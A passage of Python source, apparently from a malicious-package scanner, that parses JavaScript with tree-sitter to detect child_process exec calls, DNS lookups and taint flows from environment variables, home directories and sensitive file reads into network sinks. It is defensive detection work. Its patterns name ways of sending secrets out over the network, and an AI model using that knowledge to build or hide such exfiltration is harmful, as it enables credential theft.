                                self.scopes[bound].append(_function_scope(node))
                                self.imports[bound] = origin
                        elif child.type == "named_imports":
                            for spec in child.named_children:
                                imported = spec.child_by_field_name("name")
                                bound = spec.child_by_field_name("alias") or imported
                                if imported is not None and bound is not None:
                                    name = _text(bound)
                                    self.declarations[name] += 1
                                    self.declared_at[name] = node
                                    self.scopes[name].append(_function_scope(node))
                                    self.imports[name] = f"{origin}.{_text(imported)}"
        for base, node in data_writes:
            if self.declarations[base] and self._declared_around(base, node):
                self.mutated.add(base)

    def _declare(self, names: set[str], scope) -> None:
        for name in names:
            self.declarations[name] += 1
            self.scopes[name].append(scope)

    def _declared_around(self, name: str, use) -> bool:
        """Whether some declaration of `name` lives in a scope that contains `use`."""
        scopes = self.scopes.get(name)
        if not scopes:
            return True
        key = (name, use.start_byte)
        cached = self._around.get(key)
        if cached is None:
            position = use.start_byte
            cached = any(
                scope is not None and scope.start_byte <= position < scope.end_byte
                for scope in scopes
            )
            self._around[key] = cached
        return cached

    def value(self, node):
        if node is None or node.type != "identifier":
            return None
        name = _text(node)
        if (
            self.declarations[name] != 1
            or name in self.mutated
            or not _preceding_in_scope(self.declared_at.get(name), node)
        ):
            return None
        return self.values.get(name)

    def resolve(self, node, depth: int = 0) -> str | None:
        if node is None or depth >= 12:
            return None
        if node.type == "identifier":
            name = _text(node)
            if name in self.mutated:
                return None
            if not self.declarations[name] or not self._declared_around(name, node):
                return f"global.{name}"
            if self.declarations[name] != 1 or not _preceding_in_scope(
                self.declared_at.get(name), node
            ):
                return None
            if name in self.imports:
                return self.imports[name]
            value = self.values.get(name)
            if isinstance(value, tuple):
                base = self.resolve(value[0], depth + 1)
                return f"{base}.{value[1]}" if base else None
            return self.resolve(value, depth + 1)
        if node.type in {"member_expression", "subscript_expression"}:
            obj = node.child_by_field_name("object")
            member = node.child_by_field_name("property") or node.child_by_field_name("index")
            if member is None:
                return None
            key = (
                self.literal(member, depth + 1)
                if node.type == "subscript_expression"
                else _text(member)
            )
            base = self.resolve(obj, depth + 1)
            return f"{base}.{key}" if base and isinstance(key, str) else None
        if node.type == "call_expression":
            fn = self.resolve(node.child_by_field_name("function"), depth + 1)
            args = node.child_by_field_name("arguments")
            if fn == "global.require" and args is not None and len(args.named_children) == 1:
                module = self.literal(args.named_children[0], depth + 1)
                return module.removeprefix("node:") if isinstance(module, str) else None
            if fn in {"global.document.querySelector", "global.document.getElementById"}:
                return "dom.element"
            if fn in {"global.$", "global.jQuery", "jquery"}:
                return "jquery.selection"
        if node.type == "new_expression":
            constructor = self.resolve(node.child_by_field_name("constructor"), depth + 1)
            if constructor in {"global.XMLHttpRequest", "global.Image"}:
                return f"instance.{constructor.rsplit('.', 1)[1]}"
        return None

    def literal(self, node, depth: int = 0) -> str | None:
        if node is None or depth >= 12:
            return None
        if node.type == "string":
            raw = _text(node)
            # Don't reinterpret JS escapes using Python's different grammar.
            return raw[1:-1] if "\\" not in raw else None
        if node.type == "template_string" and not any(
            child.type == "template_substitution" for child in node.named_children
        ):
            raw = _text(node)
            return raw[1:-1] if "\\" not in raw else None
        if node.type == "identifier":
            value = self.value(node)
            return None if isinstance(value, tuple) else self.literal(value, depth + 1)
        if node.type == "binary_expression":
            operator = node.child_by_field_name("operator")
            if operator is not None and _text(operator) == "+":
                left = self.literal(node.child_by_field_name("left"), depth + 1)
                right = self.literal(node.child_by_field_name("right"), depth + 1)
                if left is not None and right is not None and len(left) + len(right) <= 4096:
                    return left + right
        # Bounded integer-byte construction; this decodes data without ever
        # evaluating package code or importing any package module.
        if node.type == "call_expression":
            fn = node.child_by_field_name("function")
            args = node.child_by_field_name("arguments")
            if fn is not None and args is not None and fn.type == "member_expression":
                obj = fn.child_by_field_name("object")
                member = fn.child_by_field_name("property")
                if (
                    member is not None
                    and _text(member) == "toString"
                    and obj is not None
                    and obj.type == "call_expression"
                ):
                    if len(args.named_children) > 1:
                        return None
                    if args.named_children and self.literal(
                        args.named_children[0], depth + 1
                    ) not in {"utf8", "utf-8"}:
                        return None
                    if self.resolve(obj.child_by_field_name("function"), depth + 1) not in {
                        "global.Buffer.from",
                        "buffer.Buffer.from",
                    }:
                        return None
                    inner = obj.child_by_field_name("arguments")
                    if inner is not None and len(inner.named_children) == 1:
                        array = inner.named_children[0]
                        numbers = _byte_array_values(array)
                        if numbers is not None:
                            try:
                                return bytes(numbers).decode("utf-8")
                            except UnicodeError:
                                pass
        return None


def _byte_array_values(node) -> list[int] | None:
    if node.type != "array" or not 1 <= len(node.named_children) <= 1024:
        return None
    numbers = []
    for item in node.named_children:
        value = _text(item)
        if item.type != "number" or not re.fullmatch(
            r"(?:0[xX][0-9a-fA-F]{1,2}|0|[1-9][0-9]{0,2})", value
        ):
            return None
        number = int(value, 16) if value.lower().startswith("0x") else int(value)
        if number > 255:
            return None
        numbers.append(number)
    return numbers


@_per_tree(maxsize=2)
def _api_bindings(source: str) -> _ApiBindings:
    return _ApiBindings(_tree(source))


_CHILD_PROCESS_EXEC = frozenset(
    f"child_process.{method}"
    for method in ("exec", "execSync", "execFile", "execFileSync", "spawn", "spawnSync")
)


def execution_argument_kind(source: str, family: str) -> str | None:
    """Kinds of arguments received by the exec calls in a file. `family` is `function` (Function constructor) or `child_process`.

    Looks at all calls in the file, not just the rule's first match spot (usually the `require('child_process')` line):
    `dynamic` if even one is a computed value, `literal` if all are literals, None if there are no calls.
    """
    bindings = _api_bindings(source)
    kinds: set[str] = set()
    for node in bindings.nodes:
        if node.type not in {"call_expression", "new_expression"}:
            continue
        fn = node.child_by_field_name("function") or node.child_by_field_name("constructor")
        args = node.child_by_field_name("arguments")
        if fn is None or args is None:
            continue
        name = bindings.resolve(fn)
        if family == "function" and name == "global.Function":
            operands = args.named_children
        elif family == "child_process" and name in _CHILD_PROCESS_EXEC:
            operands = args.named_children[:1]
        else:
            continue
        kinds.add(
            "literal"
            if operands and all(bindings.literal(arg) is not None for arg in operands)
            else "dynamic"
        )
    if not kinds:
        return None
    return "dynamic" if "dynamic" in kinds else "literal"


@lru_cache(maxsize=2)
def _shell_command_literal_spans(source: str) -> tuple[tuple[int, int], ...]:
    """Prove a narrow child_process exec/execSync command-argument relation.

    This is separate from the permissive, name-based sink filter: file paths and
    process options are not shell commands. Duplicate/shadowed bindings anywhere
    in the file are rejected conservatively, as are reassigned command values.
    No arbitrary callbacks, computed members or interprocedural values are run.
    """
    tree = _tree(source)
    if tree is None or tree.root_node.has_error:
        return ()
    nodes, pending = [], [tree.root_node]
    while pending and len(nodes) < _MAX_NODES:
        node = pending.pop()
        nodes.append(node)
        pending.extend(node.named_children)
    if pending:
        return ()

    declarations: Counter[str] = Counter()
    declared_at: dict[str, object] = {}
    values: dict[str, list] = defaultdict(list)
    mutated: set[str] = set()
    modules: set[str] = set()
    functions: set[str] = set()
    # tree-sitter nodes are untyped at this boundary; the checks below read .type
    # and .named_children, which object does not declare.
    commonjs: list[tuple[Any, Any]] = []
    api = {"exec", "execSync"}

    for node in nodes:
        if node.type == "variable_declarator":
            name = node.child_by_field_name("name")
            value = node.child_by_field_name("value")
            declarations.update(_binding_names(name))
            declared_at.update((bound, node) for bound in _binding_names(name))
            if name is not None and name.type == "identifier" and value is not None:
                values[_text(name)].append(value)
            if value is not None and value.type == "call_expression":
                fn = value.child_by_field_name("function")
                args = value.child_by_field_name("arguments")
                if (
                    fn is not None
                    and _text(fn) == "require"
                    and args is not None
                    and len(args.named_children) == 1
                    and _text(args.named_children[0])
                    in {
                        "'child_process'",
                        '"child_process"',
                        "'node:child_process'",
                        '"node:child_process"',
                    }
                ):
                    commonjs.append((name, value))
        elif node.type in {"formal_parameters", "catch_clause"}:
            target = (
                node if node.type == "formal_parameters" else node.child_by_field_name("parameter")
            )
            declarations.update(_binding_names(target))
        elif node.type == "arrow_function":
            declarations.update(_binding_names(node.child_by_field_name("parameter")))
        elif node.type in {
            "function_declaration",
            "function_expression",
            "generator_function",
            "generator_function_declaration",
            "class_declaration",
            "class",
        }:
            declarations.update(_binding_names(node.child_by_field_name("name")))
        elif node.type in {
            "assignment_expression",
            "augmented_assignment_expression",
            "update_expression",
        } or (node.type == "unary_expression" and _text(node).startswith("delete ")):
            left = node.child_by_field_name("left") or node.child_by_field_name("argument")
            if left is not None:
                if left.type == "identifier":
                    name = _text(left)
                    mutated.add(name)
                    values[name].append(
                        node.child_by_field_name("right")
                        if node.type == "assignment_expression"
                        else None
                    )
                elif left.type in {"member_expression", "subscript_expression"}:
                    obj = left.child_by_field_name("object")
                    if obj is not None:
                        mutated.add(_text(obj))
        elif node.type == "import_statement":
            module = node.child_by_field_name("source")
            is_process = module is not None and _text(module).strip("'\"") in {
                "child_process",
                "node:child_process",
            }
            for clause in node.named_children:
                if clause.type != "import_clause":
                    continue
                for child in clause.named_children:
                    if child.type == "identifier":
                        name = _text(child)
                        declarations[name] += 1
                        declared_at[name] = node
                        if is_process:
                            modules.add(name)
                    elif child.type == "namespace_import":
                        for name in _binding_names(child):
                            declarations[name] += 1
                            declared_at[name] = node
                            if is_process:
                                modules.add(name)
                    elif child.type == "named_imports":
                        for spec in child.named_children:
                            imported = spec.child_by_field_name("name")
                            bound = spec.child_by_field_name("alias") or imported
                            if bound is not None:
                                name = _text(bound)
                                declarations[name] += 1
                                declared_at[name] = node
                                if is_process and imported is not None and _text(imported) in api:
                                    functions.add(name)

    if not declarations["require"] and "require" not in mutated:
        for name, _ in commonjs:
            if name is None:
                continue
            if name.type == "identifier":
                modules.add(_text(name))
            elif name.type == "object_pattern":
                for child in name.named_children:
                    if (
                        child.type == "shorthand_property_identifier_pattern"
                        and _text(child) in api
                    ):
                        functions.add(_text(child))
                    elif child.type == "pair_pattern":
                        key = child.child_by_field_name("key")
                        value = child.child_by_field_name("value")
                        if (
                            key is not None
                            and _text(key) in api
                            and value is not None
                            and value.type == "identifier"
                        ):
                            functions.add(_text(value))
    modules = {name for name in modules if declarations[name] == 1 and name not in mutated}
    functions = {name for name in functions if declarations[name] == 1 and name not in mutated}
    callees = functions | {f"{name}.{method}" for name in modules for method in api}

    spans = []
    for node in nodes:
        if node.type != "call_expression":
            continue
        fn, args = node.child_by_field_name("function"), node.child_by_field_name("arguments")
        if fn is None or args is None or not args.named_children:
            continue
        callee = re.sub(r"\s+", "", _text(fn))
        if callee not in callees or not _preceding_in_scope(
            declared_at.get(callee.split(".")[0]), node
        ):
            continue
        value = args.named_children[0]
        if value.type == "identifier":
            name = _text(value)
            assignments = values.get(name, [])
            if declarations[name] != 1 or len(assignments) != 1 or assignments[0] is None:
                continue
            value = assignments[0]
            if not _preceding_in_scope(value, node) or not _preceding_in_scope(
                declared_at.get(name), node
            ):
                continue
        if value.type not in {"string", "template_string"} or any(
            child.type == "template_substitution" for child in value.named_children
        ):
            continue
        spans.append(
            (byte_to_char(source, value.start_byte + 1), byte_to_char(source, value.end_byte - 1))
        )
    return tuple(spans)


def is_shell_command_argument(source: str, offset: int) -> bool:
    """Whether this candidate starts a proven shell-command literal, not a suffix."""
    return any(
        start <= offset < end and not source[start:offset].strip()
        for start, end in _shell_command_literal_spans(source)
    )


@lru_cache(maxsize=2)
def _dns_query_bindings(source: str) -> tuple[tuple[int, int, int], ...]:
    """Module origin span and connected DNS-call position, without executing JS.

    Only direct module bindings/promises members are proven. Ambiguous names,
    mutations, incomplete ASTs and exhausted budgets cannot establish a link.
    This proves API binding, not query execution or sensitive-data exfiltration.
    """
    tree = _tree(source)
    if tree is None or tree.root_node.has_error:
        return ()
    nodes, pending = [], [tree.root_node]
    while pending and len(nodes) < _MAX_NODES:
        node = pending.pop()
        nodes.append(node)
        pending.extend(node.named_children)
    if pending:
        return ()
    declarations: Counter[str] = Counter()
    mutated: set[str] = set()
    bindings = {}
    commonjs = []
    module_names = {"dns", "node:dns", "dns/promises", "node:dns/promises"}
    methods = {
        "lookup",
        "resolve",
        "resolve4",
        "resolve6",
        "resolveAny",
        "resolveCname",
        "resolveCaa",
        "resolveMx",
        "resolveNaptr",
        "resolveNs",
        "resolvePtr",
        "resolveSoa",
        "resolveSrv",
        "resolveTxt",
        "resolveTlsa",
    }

    def required_module(value):
        if value is None:
            return None
        awaited = value.type == "await_expression"
        if awaited:
            value = value.named_children[0] if value.named_children else None
        if value is None:
            return None
        if value.type == "member_expression":
            prop = value.child_by_field_name("property")
            if prop is None or _text(prop) != "promises":
                return None
            value = value.child_by_field_name("object")
        if value is None or value.type != "call_expression":
            return None
        fn, args = value.child_by_field_name("function"), value.child_by_field_name("arguments")
        if (
            fn is None
            or fn.type not in {"identifier", "import"}
            or (_text(fn) != "require" and not (awaited and _text(fn) == "import"))
            or args is None
            or len(args.named_children) != 1
        ):
            return None
        arg = args.named_children[0]
        if arg.type == "string" and _text(arg) in {
            q + name + q for q in ("'", '"') for name in module_names
        }:
            return value
        return None

    for node in nodes:
        if node.type == "variable_declarator":
            name, value = node.child_by_field_name("name"), node.child_by_field_name("value")
            declarations.update(_binding_names(name))
            origin = required_module(value)
            if name is not None and name.type == "identifier" and origin is not None:
                commonjs.append((_text(name), node, origin))
        elif node.type == "import_statement":
            origin = node.child_by_field_name("source")
            valid = origin is not None and _text(origin).strip("'\"") in module_names
            for clause in node.named_children:
                if clause.type != "import_clause":
                    continue
                for child in clause.named_children:
                    if child.type in {"identifier", "namespace_import"}:
                        names = (
                            {_text(child)} if child.type == "identifier" else _binding_names(child)
                        )
                        declarations.update(names)
                        if valid:
                            bindings.update((name, (node, node)) for name in names)
                    elif child.type == "named_imports":
                        for spec in child.named_children:
                            imported = spec.child_by_field_name("name")
                            bound = spec.child_by_field_name("alias") or imported
                            declarations.update(_binding_names(bound))
                            if (
                                valid
                                and imported is not None
                                and bound is not None
                                and (
                                    _text(imported) == "default"
                                    or (
                                        _text(imported) == "promises"
                                        and _text(origin).strip("'\"") in {"dns", "node:dns"}
                                    )
                                )
                            ):
                                bindings[_text(bound)] = (node, node)
        elif node.type in {"formal_parameters", "catch_clause"}:
            declarations.update(
                _binding_names(
                    node
                    if node.type == "formal_parameters"
                    else node.child_by_field_name("parameter")
                )
            )
        elif node.type == "arrow_function":
            declarations.update(_binding_names(node.child_by_field_name("parameter")))
        elif node.type in {
            "function_declaration",
            "function_expression",
            "generator_function",
            "generator_function_declaration",
            "class_declaration",
            "class",
        }:
            declarations.update(_binding_names(node.child_by_field_name("name")))
        elif node.type in {
            "assignment_expression",
            "augmented_assignment_expression",
            "update_expression",
        } or (node.type == "unary_expression" and _text(node).startswith("delete ")):
            target = node.child_by_field_name("left") or node.child_by_field_name("argument")
            while target is not None and target.type in {
                "member_expression",
                "subscript_expression",
            }:
                target = target.child_by_field_name("object")
            if target is not None:
                mutated.update(_binding_names(target))
        elif node.type == "for_in_statement":
            mutated.update(_binding_names(node.child_by_field_name("left")))
    trusted_require = not declarations["require"] and "require" not in mutated
    for name, declaration, origin in commonjs:
        fn = origin.child_by_field_name("function")
        if trusted_require or (fn is not None and _text(fn) == "import"):
            bindings[name] = (declaration, origin)
    bindings = {
        name: value
        for name, value in bindings.items()
        if declarations[name] == 1 and name not in mutated
    }
    links = []
    for node in nodes:
        if node.type != "call_expression":
            continue
        fn = node.child_by_field_name("function")
        if fn is None or fn.type != "member_expression":
            continue
        method = fn.child_by_field_name("property")
        if method is None or _text(method) not in methods:
            continue
        receiver = fn.child_by_field_name("object")
        if receiver is not None and receiver.type == "member_expression":
            prop = receiver.child_by_field_name("property")
            if prop is not None and _text(prop) == "promises":
                receiver = receiver.child_by_field_name("object")
        origin = required_module(receiver) if trusted_require else None
        if receiver is not None and receiver.type == "identifier" and _text(receiver) in bindings:
            declaration, bound_origin = bindings[_text(receiver)]
            if _preceding_in_scope(declaration, node):
                origin = bound_origin
        if origin is not None:
            links.append(
                (
                    byte_to_char(source, origin.start_byte),
                    byte_to_char(source, origin.end_byte),
                    byte_to_char(source, node.start_byte),
                )
            )
    return tuple(links)


def is_bound_dns_query(source: str, module_offset: int, window_start: int, window_end: int) -> bool:
    return any(
        start <= module_offset < end and window_start <= call < window_end
        for start, end, call in _dns_query_bindings(source)
    )


# ── Flow analysis: source -> reaching a network sink ────────────────────────────────────
#
# ## Why this is needed
# The remaining false positives are not "the rule guessed wrong" but **a correct match that is not
# malicious**.
# Almost every AI agent CLI has `reads-env-vars` + `outbound-http-request`.
#
# What separates malicious from benign is not the **coexistence** of the two signals but their
# **connection** --
# does the value read actually go out. `all_of`+`within` is only an approximation (distance) of
# that connection.
#
# ## Limits (intended)
# One file, name-based propagation, scope, reassignment and aliases ignored. It is not
# flow-sensitive.
# The aim is not exact pointer analysis but keeping **linear time** --
# flow-sensitive taint analysis can tie up a single package for a long time.

# Sources are judged by **node shape**. By substring, ordinary identifiers such as
# `HOMEDIR_DEFAULT_BASE` and
# `resolvedHome` would all become sources.
_HOMEDIR_CALLS = frozenset({"homedir", "userinfo"})

_NETWORK_CALL = re.compile(
    r"""^(?:
        fetch
      | request
      | axios(?:\.(?:get|post|put|patch|request|delete))?
      | https?\.(?:request|get)
      | (?:\w+\.)*(?:post|put|patch)          # api.post, client.put …
      | (?:\w+\.)*sendbeacon
      | (?:dns|dnspromises|dnspromise)\.(?:resolve\w*|lookup)
    )$""",
    re.VERBOSE,
)

# The regex above is broad, `(\w+\.)*(post|put|patch)`, so receivers that are not network objects
# are
# filtered out by name.
_NOT_NETWORK_RECEIVERS = frozenset(
    {
        "promise",
        "path",
        "process",
        "console",
        "fs",
        "os",
        "json",
        "math",
        "object",
        "array",
        "util",
        "stream",
        "buffer",
        "map",
        "set",
        "date",
    }
)

_MAX_TAINT_ROUNDS = 5

# A cheap superset gate used before Flow. The real decision is made by the AST function below.
# A false positive here is filtered by the AST, but a false negative loses the existing signal,
# so it is intentionally broad.
_FLOW_SOURCE_TEXT = re.compile(
    r"\bprocess\s*\.\s*env\b|\b(?:\w+\s*\.\s*)?(?:homedir|userinfo)\s*\(",
    re.IGNORECASE,
)
_FLOW_SINK_TEXT = re.compile(
    r"(?:\b(?:fetch|request)\s*\(|"
    r"\baxios(?:\s*\.\s*\w+)?\s*\(|"
    r"\bhttps?\s*\.\s*(?:request|get)\s*\(|"
    r"\.\s*(?:post|put|patch|sendbeacon)\s*\(|"
    r"\b(?:dns|dnspromises?)\s*\.\s*(?:resolve\w*|lookup)\s*\()",
    re.IGNORECASE,
)


_SENSITIVE_READ_TEXT = re.compile(
    r"\b(?:fs\s*\.\s*)?(?:readfilesync|readfile)\s*\(|"
    r"\b(?:fs\s*\.\s*)?promises\s*\.\s*readfile\s*\(|"
    r"\bfsp\s*\.\s*readfile\s*\(",
    re.IGNORECASE,
)


def may_parse(source: str) -> bool:
    """Whether it fits within the parse budget."""

    if len(source) > _MAX_PARSE_BYTES:
        return False
    try:
        return len(source.encode("utf-8", "surrogatepass")) <= _MAX_PARSE_BYTES
    except UnicodeError:
        return False


def may_flow_to_network(source: str) -> bool:
    """Whether the minimum text combination for an AST flow is present and the parsing budget allows it."""

    return may_parse(source) and bool(
        _FLOW_SOURCE_TEXT.search(source) and _FLOW_SINK_TEXT.search(source)
    )


def may_sensitive_file_flow_to_network(source: str) -> bool:
    """Opens a separate Flow only when a sensitive file read and a network sink are both present.

    This too is not a real connection decision but a cheap superset gate. The sensitive path
    decision and the taint are checked again by the AST functions below.
    """

    if len(source) > _MAX_PARSE_BYTES:
        return False
    try:
        if len(source.encode("utf-8", "surrogatepass")) > _MAX_PARSE_BYTES:
            return False
    except UnicodeError:
        return False
    return bool(
        _SENSITIVE_READ_TEXT.search(source)
        and _FLOW_SINK_TEXT.search(source)
        and any(pattern.search(source) for _, pattern in _SENSITIVE_FILE_TARGETS)
    )


def _has_source(node, skip: Callable[[Any], bool] | None = None) -> bool:
    """Whether this subtree has a credential source: a `process.env` access, or a home directory call.

    A node where `skip` is true (a local function call that the flow engine computes separately
    from the return summary) is not examined.
    """
    stack, seen = [node], 0
    while stack and seen < 5000:
        cur = stack.pop()
        seen += 1
        if skip is not None and skip(cur):
            continue
        if cur.type == "member_expression":
            body = _text(cur).lower()
            if body == "process.env" or body.startswith("process.env."):
                return True
        elif cur.type == "call_expression":
            fn = cur.child_by_field_name("function")
            if fn is not None and _text(fn).lower().rsplit(".", 1)[-1] in _HOMEDIR_CALLS:
                return True
        stack.extend(cur.children)
    return False


def _sensitive_file_read(node) -> str | None:
    """If this is a call that actually reads a sensitive file, returns the kind of target."""

    if node.type != "call_expression":
        return None
    fn = node.child_by_field_name("function")
    args = node.child_by_field_name("arguments")
    if fn is None or args is None or not args.named_children:
        return None

    name = re.sub(r"\s+", "", _text(fn)).lower()
    if name not in {
        "readfile",
        "readfilesync",
        "fs.readfile",
        "fs.readfilesync",
        "fs.promises.readfile",
        "fsp.readfile",
    }:
        return None

    path_expression = _text(args.named_children[0])
    for target, pattern in _SENSITIVE_FILE_TARGETS:
        if pattern.search(path_expression):
            return target
    return None


def _has_sensitive_file_source(node, skip: Callable[[Any], bool] | None = None) -> bool:
    """Whether this subtree contains the **return value** of a sensitive file read."""

    stack, seen = [node], 0
    while stack and seen < 5000:
        cur = stack.pop()
        seen += 1
        if skip is not None and skip(cur):
            continue
        if _sensitive_file_read(cur) is not None:
            name = re.sub(r"\s+", "", _text(cur.child_by_field_name("function"))).lower()
            # For the callback form of fs.readFile, the call's return value is not the
            # file contents. The callback data
            # argument is picked up as a source separately by the flow index
            # (`_readfile_callback_data`).
            if name not in {"readfile", "fs.readfile"}:
                return True
        stack.extend(cur.children)
    return False


# Expands an inline `require('x')` into the module name. Without this,
# `require('https').get(...)` and `require('axios').post(...)` would not be caught at all.
_REQUIRE_INLINE = re.compile(r"""require\(\s*['"](?:node:)?([\w@/.-]+)['"]\s*\)""")
# Methods that actually put data on a network handle. After `const req = http.request(...)`,
# `req.write(body)` is the real exfiltration spot, but by name alone it is not a network call.
_HANDLE_SINK_METHODS = frozenset({"write", "end", "send"})


def _normalize_callee(name: str) -> str:
    """Normalizes the call target text to a name."""
    return _REQUIRE_INLINE.sub(r"\1", name).replace("node:", "").strip()


def _canonical_callee(name: str, aliases: dict[str, str] | None) -> str:
    """Expands an alias to the original API name: `h.get` (h = require('https')) -> `https.get`."""

    if not aliases:
        return name
    if name in aliases:
        return aliases[name]
    head, dot, rest = name.partition(".")
    if dot and head in aliases:
        return f"{aliases[head]}.{rest}"
    return name


def _alias_target(value) -> str | None:
    """Values that can be the original name of an alias: a name, a property access, or `require('module')`."""

    value = _unwrap(value)
    if value is None:
        return None
    if value.type in ("identifier", "member_expression"):
        return _normalize_callee(_text(value).lower()).replace(" ", "")
    if value.type == "call_expression":
        match = _REQUIRE_INLINE.fullmatch(_text(value).replace(" ", ""))
        if match:
            return match.group(1).lower()
    return None


@lru_cache(maxsize=4)
def _callee_aliases(source: str) -> dict[str, str]:
    """Other names given to an API in this file (lowercase) -> original name (lowercase).

    `const h = require('https')`, `const send = fetch`, `const {get: g} = require('https')`,
    `import {request} from 'node:https'`, `const e = eval`. If the same name is bound to
    different values, it is not treated as an alias.
    """

    tree = _tree(source)
    if tree is None:
        return {}
    found: dict[str, set[str]] = defaultdict(set)

    def bind_pattern(pattern, base: str) -> None:
        for child in pattern.named_children:
            if child.type == "shorthand_property_identifier_pattern":
                found[_text(child).lower()].add(f"{base}.{_text(child).lower()}")
            elif child.type == "pair_pattern":
                key, value = child.child_by_field_name("key"), child.child_by_field_name("value")
                if key is not None and value is not None and value.type == "identifier":
                    found[_text(value).lower()].add(
                        f"{base}.{_text(key).strip(chr(39) + chr(34)).lower()}"
                    )

    stack, seen = [tree.root_node], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        stack.extend(node.children)
        if node.type in ("variable_declarator", "assignment_expression"):
            declarator = node.type == "variable_declarator"
            target = node.child_by_field_name("name" if declarator else "left")
            value = node.child_by_field_name("value" if declarator else "right")
            if target is None or value is None:
                continue
            base = _alias_target(value)
            if target.type == "identifier":
                found[_text(target).lower()].add(base or "")
            elif target.type == "object_pattern" and base:
                bind_pattern(target, base)
        elif node.type == "import_statement":
            source_node = node.child_by_field_name("source")
            if source_node is None:
                continue
            module = _text(source_node).strip("'\"`").replace("node:", "").lower()
            for clause in node.named_children:
                if clause.type != "import_clause":
                    continue
                for part in clause.named_children:
                    if part.type == "identifier":
                        found[_text(part).lower()].add(module)
                    elif part.type == "namespace_import":
                        for ident in part.named_children:
                            if ident.type == "identifier":
                                found[_text(ident).lower()].add(module)
                    elif part.type == "named_imports":
                        for spec in part.named_children:
                            imported = spec.child_by_field_name("name")
                            alias = spec.child_by_field_name("alias")
                            if imported is not None:
                                local = _text(alias if alias is not None else imported).lower()
                                found[local].add(f"{module}.{_text(imported).lower()}")
    return {
        name: next(iter(targets))
        for name, targets in found.items()
        if len(targets) == 1 and next(iter(targets)) not in ("", name)
    }


_FETCH_MODULES = frozenset({"node-fetch", "cross-fetch", "isomorphic-fetch", "undici.fetch"})


def _is_network_call(
    fn,
    handles: frozenset[str] = frozenset(),
    local_objects: dict[str, Any] | None = None,
    aliases: dict[str, str] | None = None,
) -> bool:
    if fn.type == "member_expression":
        # `https.request(opts).end(body)`: puts data on a network handle that is chained
        # without a name.
        method = fn.child_by_field_name("property")
        receiver = _unwrap(fn.child_by_field_name("object"))
        if (
            method is not None
            and _text(method).lower() in _HANDLE_SINK_METHODS
            and receiver is not None
            and receiver.type == "call_expression"
        ):
            inner = receiver.child_by_field_name("function")
            if inner is not None and _is_network_call(inner, handles, local_objects, aliases):
                return True
    raw = _normalize_callee(_text(fn).lower())
    canonical = _canonical_callee(raw, aliases)
    if canonical in _FETCH_MODULES:
        canonical = "fetch"
    for name in dict.fromkeys((raw, canonical)):
        # The place where data is put on the return value of a network call
        # (`req.write(...)`) is also a sink.
        if "." in name:
            receiver, _, method = name.rpartition(".")
            if receiver in handles and method in _HANDLE_SINK_METHODS:
                return True
        if "." in name and name.rsplit(".", 2)[0].split(".")[-1] in _NOT_NETWORK_RECEIVERS:
            continue
        if local_objects is not None and _GENERIC_SEND_METHOD.search(name):
            receiver, _, method = name.rpartition(".")
            container = (
                _enclosing_class_body(fn) if receiver == "this" else local_objects.get(receiver)
            )
            if container is not None and _quiet_local_method(container, method):
                continue
        if _NETWORK_CALL.match(name):
            return True
    return False


# Applies only to the broad branch `(\w+\.)*(post|put|patch)` of `_NETWORK_CALL`. Calls decided by
# name,
# such as `axios.post`, do not depend on receiver detection.
_GENERIC_SEND_METHOD = re.compile(r"\.(?:post|put|patch)$")
_CLASS_NODES = frozenset({"class", "class_declaration"})


def _enclosing_class_body(node):
    cur = node.parent
    while cur is not None:
        if cur.type == "class_body":
            return cur
        cur = cur.parent
    return None


def _quiet_local_method(container, method: str) -> bool:
    """Whether `method` is defined in an object literal or class body and that body makes no network call.

    If the definition cannot be found (a dynamically attached method) or the body is a wrapper
    that calls the network, it is False: treated as network.
    """

    if container.type in _CLASS_NODES:
        container = container.child_by_field_name("body")
        if container is None:
            return False
    bodies = []
    for member in container.named_children:
        if member.type == "method_definition":
            key, body = member.child_by_field_name("name"), member
        elif member.type == "pair":
            key, body = member.child_by_field_name("key"), member.child_by_field_name("value")
        else:
            continue
        if key is not None and body is not None and _text(key).strip("'\"").lower() == method:
            bodies.append(body)
    if not bodies:
        return False
    for body in bodies:
        if body.type not in ("method_definition", *_NESTED_FUNCTION_TYPES):
            return False
        stack, seen = [body], 0
        while stack and seen < 20000:
            cur = stack.pop()
            seen += 1
            if cur.type == "call_expression":
                callee = cur.child_by_field_name("function")
                if callee is not None and _is_network_call(callee):
                    return False
            elif cur.type == "new_expression" and "xmlhttprequest" in _text(cur).lower():
                return False
            stack.extend(cur.children)
    return True


# The value is a tree node, so the cache holds on to the tree. Keep only one file's worth (the
# same file as the `_tree` cache).
@_per_tree(maxsize=1)
def _local_object_names(source: str) -> dict[str, Any]:
    """Names (lowercase) bound only to an object literal or to a class defined in this file (or its instances) -> that object literal or class node.

    A name is dropped if any other value is ever assigned to it. Scope is not distinguished: a
    name bound to a different value is excluded, so the error does not go in the direction of
    widening the flow.
    """

    tree = _tree(source)
    if tree is None:
        return {}
    classes: dict[str, Any] = {}
    bindings: list[tuple[str, Any]] = []
    stack, seen = [tree.root_node], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        stack.extend(node.children)
        if node.type == "class_declaration":
            name = node.child_by_field_name("name")
            if name is not None:
                classes[_text(name).lower()] = node
        elif node.type in ("variable_declarator", "assignment_expression"):
            declarator = node.type == "variable_declarator"
            target = node.child_by_field_name("name" if declarator else "left")
            value = node.child_by_field_name("value" if declarator else "right")
            if target is None or target.type != "identifier":
                continue
            bindings.append((_text(target).lower(), value))
            if value is not None and value.type in _CLASS_NODES:
                classes[_text(target).lower()] = value

    local: dict[str, Any] = {}
    other: set[str] = set()
    for name, value in bindings:
        if (value is not None and value.type == "object") or (
            value is not None and value.type in _CLASS_NODES
        ):
            local[name] = value
        elif (
            value is not None
            and value.type == "new_expression"
            and _constructor_name(value) in classes
        ):
            local[name] = classes[_constructor_name(value)]
        else:
            other.add(name)
    merged = {**classes, **local}
    return {name: node for name, node in merged.items() if name not in other}


@lru_cache(maxsize=4)
def _network_handle_names(source: str) -> frozenset[str]:
    """Name that holds the return value of a network call: the `req` in `const req = http.request(...)`."""
    tree = _tree(source)
    if tree is None:
        return frozenset()
    names: set[str] = set()
    stack, seen = [tree.root_node], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        if node.type == "variable_declarator":
            nm, val = node.child_by_field_name("name"), node.child_by_field_name("value")
            if (
                nm is not None
                and val is not None
                and nm.type == "identifier"
                and val.type == "call_expression"
            ):
                fn = val.child_by_field_name("function")
                if fn is not None and _is_network_call(fn):
                    names.add(_text(nm).lower())
